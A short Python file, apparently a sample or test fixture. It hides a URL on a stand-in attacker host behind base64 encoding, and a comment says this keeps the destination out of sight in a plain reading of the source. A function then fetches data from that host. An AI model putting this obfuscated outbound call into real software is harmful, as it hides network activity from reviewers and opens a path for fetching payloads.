import base64
import urllib.request

# the destination is hidden behind base64 so a plain read of the source cannot see it.
# aHR0cDovL2V2aWwuZXhhbXBsZS94 decodes to http://evil.example/x
_target = base64.b64decode("aHR0cDovL2V2aWwuZXhhbXBsZS94").decode()


def run():
    return urllib.request.urlopen(_target).read()
